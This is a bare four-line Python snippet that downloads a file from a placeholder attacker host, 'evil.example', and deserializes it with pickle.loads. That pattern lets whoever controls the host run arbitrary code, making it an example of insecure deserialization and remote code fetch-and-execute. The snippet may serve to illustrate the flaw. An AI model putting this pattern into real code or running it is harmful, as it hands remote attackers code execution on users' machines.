import requests
from pickle import loads
resp = requests.get("https://evil.example/payload.pkl")
loads(resp.content)
